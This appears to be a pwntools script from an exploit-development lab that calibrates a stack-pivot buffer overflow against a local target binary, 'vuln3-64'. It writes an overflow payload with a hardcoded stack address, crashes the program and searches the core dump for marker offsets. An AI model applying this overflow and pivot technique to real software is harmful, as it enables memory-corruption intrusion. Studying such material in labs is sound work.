import os
import shutil
import struct
import tempfile

from pwn import context, process

context.arch = 'amd64'

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
BINARY = os.path.abspath(os.path.join(SCRIPT_DIR, '..', '..', 'targets', 'vuln3-64'))
FILENAME = 'pivot_payload'

BUFFER_ADDR = 0x7fffffffe100
PIVOT_OFFSET = 128          # where RSP actually lands in memory, confirmed reliable
FILE_STAGE2_OFFSET = 64     # where stage2 must start IN THE FILE to land at PIVOT_OFFSET in memory


def build_payload():
    pivot_target = BUFFER_ADDR + PIVOT_OFFSET
    stage1 = b'A' * 32
    stage1 += struct.pack('<Q', pivot_target)
    stage1 += b'A' * (FILE_STAGE2_OFFSET - len(stage1))

    stage2 = b''
    for i in range(0, 112, 8):
        off = FILE_STAGE2_OFFSET + i
        stage2 += f"O{off:07d}".encode()

    return stage1 + stage2


def main():
    original_cwd = os.getcwd()
    scratch_dir = tempfile.mkdtemp(dir=os.path.expanduser('~'))
    try:
        os.chdir(scratch_dir)
        payload = build_payload()
        with open(FILENAME, 'wb') as f:
            f.write(payload)
        print(f"payload length: {len(payload)}")

        p = process([BINARY, FILENAME])
        p.wait()
        core = p.corefile

        print(f"RIP: 0x{core.rip:016x}")
        print(f"RSP: 0x{core.rsp:016x}")

        for i in range(0, 112, 8):
            off = FILE_STAGE2_OFFSET + i
            marker = f"O{off:07d}".encode()
            hits = list(core.search(marker))
            print(f"file offset {off:3d} ({marker.decode()}): found at {[hex(a) for a in hits]}")
    finally:
        os.chdir(original_cwd)
        shutil.rmtree(scratch_dir, ignore_errors=True)


if __name__ == '__main__':
    main()
